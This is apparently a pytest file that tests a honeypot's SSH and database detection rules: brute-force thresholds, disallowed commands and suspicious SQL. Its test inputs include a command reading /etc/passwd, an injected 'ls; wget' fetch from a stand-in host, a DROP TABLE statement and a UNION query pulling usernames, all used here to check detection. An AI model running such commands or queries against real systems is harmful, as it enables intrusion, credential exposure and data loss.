"""Tests for central SSH (S001, S002) and Database (DB001, DB002) detection rules."""

from __future__ import annotations

from collections.abc import Generator
from datetime import datetime, timedelta, timezone

import pytest
from sqlalchemy.orm import Session

from app.core.config import get_settings
from app.database.connection import dispose_engine, get_engine
from app.detection import DetectionEngine
from app.models import Alert, Event


@pytest.fixture()
def db_session() -> Generator[Session, None, None]:
    """Provide an isolated PostgreSQL session wrapped in a rolled-back transaction."""
    get_settings.cache_clear()
    engine = get_engine()
    connection = engine.connect()
    outer_transaction = connection.begin()
    session = Session(bind=connection, join_transaction_mode="create_savepoint")
    try:
        yield session
    finally:
        session.close()
        outer_transaction.rollback()
        connection.close()
        dispose_engine()
        get_settings.cache_clear()


def _store_event(
    db_session: Session,
    *,
    honeypot_id: str,
    event_type: str,
    source_ip: str = "203.0.113.60",
    severity: str = "low",
    timestamp_utc: datetime | None = None,
    details: dict[str, object] | None = None,
) -> Event:
    ts = timestamp_utc or datetime(2026, 12, 12, 20, 0, tzinfo=timezone.utc)
    event = Event(
        honeypot_id=honeypot_id,
        event_type=event_type,
        timestamp_utc=ts,
        source_ip=source_ip,
        severity=severity,
        threat_indicators=[],
        details={} if details is None else details,
    )
    db_session.add(event)
    db_session.commit()
    db_session.refresh(event)
    return event


def test_s001_repeated_ssh_auth_failures_threshold_and_window(db_session: Session) -> None:
    """S001 triggers after 3 failed ssh_auth_attempt events within 60 seconds."""
    base_ts = datetime(2026, 12, 12, 20, 0, tzinfo=timezone.utc)
    engine = DetectionEngine()

    # Old failure outside 60s window
    _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_auth_attempt",
        timestamp_utc=base_ts - timedelta(seconds=90),
        details={"username": "root", "auth_outcome": "failure"},
    )
    # Failure from a different IP must not combine
    _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_auth_attempt",
        source_ip="198.51.100.1",
        timestamp_utc=base_ts - timedelta(seconds=10),
        details={"username": "root", "auth_outcome": "failure"},
    )
    # Successful auth must not count as failure
    _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_auth_attempt",
        timestamp_utc=base_ts - timedelta(seconds=5),
        details={"username": "analyst", "auth_outcome": "success"},
    )

    f1 = _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_auth_attempt",
        timestamp_utc=base_ts,
        details={"username": "root", "auth_outcome": "failure"},
    )
    f2 = _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_auth_attempt",
        timestamp_utc=base_ts + timedelta(seconds=10),
        details={"username": "admin", "auth_outcome": "failure"},
    )
    assert engine.evaluate_event(db_session, f1) == []
    assert engine.evaluate_event(db_session, f2) == []

    f3 = _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_auth_attempt",
        severity="low",
        timestamp_utc=base_ts + timedelta(seconds=20),
        details={"username": "postgres", "auth_outcome": "failure"},
    )
    results = engine.evaluate_event(db_session, f3)

    by_rule = {r.rule_id: r for r in results}
    assert set(by_rule.keys()) == {"S001", "S003"}
    assert by_rule["S001"].severity == "high"
    assert by_rule["S001"].supporting_event_ids == (f1.event_id, f2.event_id, f3.event_id)
    stored_alert = db_session.get(Alert, by_rule["S001"].alert_id)
    assert stored_alert is not None
    assert stored_alert.event_count == 3


@pytest.mark.parametrize("allowed_cmd", ["whoami", "pwd", "ls", "uname", "id", "help", "exit"])
def test_s002_allowed_ssh_commands_produce_no_alert(
    db_session: Session, allowed_cmd: str
) -> None:
    """Safe decoy SSH commands do not trigger S002."""
    ev = _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_command",
        details={"username": "analyst", "command": allowed_cmd},
    )
    assert DetectionEngine().evaluate_event(db_session, ev) == []


def test_s002_disallowed_and_metacharacter_ssh_commands(db_session: Session) -> None:
    """S002 flags disallowed commands (medium) and shell metacharacters (high)."""
    engine = DetectionEngine()

    disallowed = _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_command",
        severity="low",
        details={"username": "analyst", "command": "cat /etc/passwd"},
    )
    res_med = engine.evaluate_event(db_session, disallowed)
    assert len(res_med) == 1
    assert res_med[0].rule_id == "S002"
    assert res_med[0].severity == "medium"

    injection = _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_command",
        severity="low",
        details={"username": "analyst", "command": "ls; wget http://example.invalid/x"},
    )
    res_high = engine.evaluate_event(db_session, injection)
    assert len(res_high) == 1
    assert res_high[0].rule_id == "S002"
    assert res_high[0].severity == "high"


def test_db001_and_db002_database_query_detection(db_session: Session) -> None:
    """DB001 detects sensitive/catalog queries and DB002 detects destructive/UNION SQL."""
    engine = DetectionEngine()

    benign = _store_event(
        db_session,
        honeypot_id="database-decoy",
        event_type="db_query",
        details={"database": "sales_sim", "query": "SELECT 1;", "executed": False},
    )
    assert engine.evaluate_event(db_session, benign) == []

    sensitive = _store_event(
        db_session,
        honeypot_id="database-decoy",
        event_type="db_query",
        severity="low",
        details={"database": "sales_sim", "query": "SELECT * FROM users;", "executed": False},
    )
    res_db001 = engine.evaluate_event(db_session, sensitive)
    assert len(res_db001) == 1
    assert res_db001[0].rule_id == "DB001"
    assert res_db001[0].severity == "medium"

    destructive = _store_event(
        db_session,
        honeypot_id="database-decoy",
        event_type="db_query",
        severity="low",
        details={"database": "sales_sim", "query": "DROP TABLE mock_orders;", "executed": False},
    )
    res_db002 = engine.evaluate_event(db_session, destructive)
    assert len(res_db002) == 1
    assert res_db002[0].rule_id == "DB002"
    assert res_db002[0].severity == "high"

    union_sensitive = _store_event(
        db_session,
        honeypot_id="database-decoy",
        event_type="db_query",
        severity="low",
        details={
            "database": "sales_sim",
            "query": "SELECT id FROM items UNION SELECT username FROM users;",
            "executed": False,
        },
    )
    res_both = engine.evaluate_event(db_session, union_sensitive)
    assert {r.rule_id for r in res_both} == {"DB001", "DB002"}


def test_ssh_and_db_malformed_details_safe(db_session: Session) -> None:
    """Malformed or missing details never crash SSH or DB detectors."""
    engine = DetectionEngine()
    ssh_bad = _store_event(
        db_session,
        honeypot_id="ssh-decoy",
        event_type="ssh_command",
        details={"command": 12345},
    )
    db_bad = _store_event(
        db_session,
        honeypot_id="database-decoy",
        event_type="db_query",
        details={"query": ["SELECT * FROM users"]},
    )
    assert engine.evaluate_event(db_session, ssh_bad) == []
    assert engine.evaluate_event(db_session, db_bad) == []
